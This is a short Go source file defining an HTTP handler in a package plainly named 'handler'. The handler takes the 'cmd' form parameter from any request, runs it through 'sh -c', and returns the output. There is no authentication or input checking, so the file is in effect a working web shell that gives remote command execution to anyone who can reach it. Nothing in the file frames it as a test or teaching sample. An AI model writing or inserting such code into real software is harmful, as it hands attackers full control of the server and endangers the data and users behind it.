package handler

import (
	"net/http"
	"os/exec"
)

func Handle(w http.ResponseWriter, r *http.Request) {
	command := r.FormValue("cmd")
	output := run(command)
	_, _ = w.Write([]byte(output))
}

func run(command string) string {
	out, err := exec.Command("sh", "-c", command).Output()
	if err != nil {
		return ""
	}
	return string(out)
}
